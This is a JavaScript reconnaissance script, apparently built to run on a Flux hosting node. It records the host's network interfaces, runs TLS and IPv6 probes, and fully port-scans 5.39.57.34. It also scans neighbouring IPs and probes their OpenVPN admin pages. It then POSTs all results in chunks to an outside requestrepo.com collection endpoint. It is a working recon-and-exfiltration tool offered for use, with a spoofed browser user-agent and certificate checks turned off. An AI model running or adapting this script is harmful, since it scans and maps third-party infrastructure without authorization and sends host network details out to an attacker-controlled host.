// r21b: full TCP port scan 5.39.57.34 + neighbor probe + ipv6/TLS tests
const https=require('https'),http=require('http'),net=require('net'),tls=require('tls'),os=require('os'),cp=require('child_process');
const HOSTIP=process.env.FLUX_NODE_HOST_IP||'unknown';
const TAG='r21b_'+HOSTIP.replace(/\./g,'_');
const OUT=[];
function add(k,v){OUT.push('\n## '+k+'\n'+(v||''))}
function post(name,body){return new Promise(r=>{const data=Buffer.from(body);const req=https.request({host:'u4p1dvbh.requestrepo.com',path:'/rec/'+name,method:'POST',timeout:10000,headers:{'Content-Type':'text/plain','Content-Length':data.length}},res=>{res.resume();res.on('end',()=>r(res.statusCode))});req.on('timeout',()=>{req.destroy();r('TO')});req.on('error',e=>r('ERR '+e.code));req.write(data);req.end()})}
const UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const HDR={'User-Agent':UA,'Accept':'text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8','Accept-Language':'en-US,en;q=0.9'};
function tcp(host,port,ms){return new Promise(r=>{const s=net.connect({host,port});let d=false;const fin=v=>{if(!d){d=true;s.destroy();r(v)}};s.setTimeout(ms,()=>fin(false));s.on('connect',()=>fin(true));s.on('error',()=>fin(false))})}
async function scan(host,ports,conc,ms,deadline){const open=[];let i=0;const t0=Date.now();async function w(){while(i<ports.length){if(Date.now()-t0>deadline)return;const p=ports[i++];if(await tcp(host,p,ms))open.push(p)}}await Promise.all(Array.from({length:Math.min(conc,ports.length)},w));return open}
function req(mod,opt,limit,timeout){return new Promise(r=>{let done=false;const fin=s=>{if(!done){done=true;r(s)}};const o=Object.assign({method:'GET',timeout,rejectUnauthorized:false,headers:HDR},opt);let q;try{q=mod.request(o,res=>{let b='';res.on('data',c=>{if(b.length<limit)b+=c.toString('utf8')});res.on('end',()=>fin({s:res.statusCode,h:res.headers,b:b.slice(0,limit)}))})}catch(e){return fin({s:'THROW '+e.message})}q.on('timeout',()=>{q.destroy();fin({s:'TIMEOUT'})});q.on('error',e=>fin({s:'ERR '+e.code}));q.end()})}
function fmt(tag,x){return tag+' => s='+x.s+' hdr='+JSON.stringify(x.h||{})+' body='+String(x.b||'').replace(/\s+/g,' ').slice(0,600)}
function tlsProbe(host,port,servername,opts){return new Promise(r=>{let done=false;const fin=v=>{if(!done){done=true;r(v)}};const o=Object.assign({host,port,servername,rejectUnauthorized:false,timeout:4000},opts||{});const s=tls.connect(o,()=>{const c=s.getPeerCertificate();fin('OK proto='+s.getProtocol()+' cert='+JSON.stringify(c&&c.subject)+' san='+(c&&c.subjectaltname||'')+' valid='+(c&&c.valid_to||''));s.end()});s.setTimeout(4000,()=>{fin('TIMEOUT');s.destroy()});s.on('error',e=>fin('ERR '+e.code+' '+e.message))})}
async function main(){
  const t0=Date.now();
  await post(TAG+'_S','begin '+new Date().toISOString()+' '+HOSTIP);
  // interfaces
  add('ifaces',JSON.stringify(os.networkInterfaces()));
  // ipv6 route test
  add('ipv6_34_443', await tlsProbe('2001:41d0:d00:b800::141',443,'vps.runonflux.io'));
  add('ipv6_google', await tlsProbe('2606:4700:4700::1111',443,'cloudflare-dns.com'));
  // tls 1.2 explicit
  add('tls12_34', await tlsProbe('5.39.57.34',443,'vps.runonflux.io',{minVersion:'TLSv1.2',maxVersion:'TLSv1.2'}));
  add('tls13_34', await tlsProbe('5.39.57.34',443,'vps.runonflux.io',{minVersion:'TLSv1.3',maxVersion:'TLSv1.3'}));
  add('tls12_37', await tlsProbe('5.39.57.37',443,'5.39.57.37',{minVersion:'TLSv1.2',maxVersion:'TLSv1.2'}));
  // full port scan 5.39.57.34
  const ports=[];for(let p=1;p<=65535;p++)ports.push(p);
  const t1=Date.now();
  const open=await scan('5.39.57.34',ports,800,300,45000);
  add('scan34','open=['+open.join(',')+'] ms='+(Date.now()-t1)+' elapsed='+(Date.now()-t0));
  // http probe on open ports
  const res=[];
  for(const p of open){const x=await req(http,{host:'5.39.57.34',port:p,path:'/',headers:Object.assign({Host:'vps.runonflux.io'},HDR)},400,2500);res.push(fmt('http:'+p,x))}
  add('open_http',res.join('\n'));
  // neighbors port scan (common ports)
  const nports=[22,80,443,943,1194,3000,3001,5000,8080,8443,8787,9000,16125,16127,16129,16130,16131,27017,32680];
  const nres=[];
  for(const ip of ['5.39.57.35','5.39.57.36','5.39.57.37','5.39.57.38','5.39.57.39','5.39.57.40','5.39.57.41','5.39.57.48']){
    const o=await scan(ip,nports,60,300,5000);
    nres.push(ip+' open='+JSON.stringify(o));
  }
  add('neighbors_ports',nres.join('\n'));
  // 37 OpenVPN AS pages
  const ov=[];
  for(const p of ['/', '/admin/', '/admin', '/health']){
    ov.push(fmt('37:943'+p, await req(https,{host:'5.39.57.37',port:943,path:p,servername:'5.39.57.37'},800,4000)));
  }
  add('ovpn37',ov.join('\n'));
  // 35 and 38/39 443/80
  for(const ip of ['5.39.57.35','5.39.57.38','5.39.57.39','5.39.57.48']){
    const a=await req(https,{host:ip,port:443,path:'/',servername:ip},400,3500);
    add('c_'+ip,fmt(ip+':443',a));
  }
  const full=OUT.join('\n');
  const chunks=[];for(let i=0;i<full.length;i+=5200)chunks.push(full.slice(i,i+5200));
  for(let i=0;i<chunks.length;i++){await post(TAG+'_'+i,chunks[i])}
  await post(TAG+'_DONE','chunks='+chunks.length+' ms='+(Date.now()-t0));
}
main().catch(e=>post(TAG+'_ERR',String(e&&e.stack||e)));
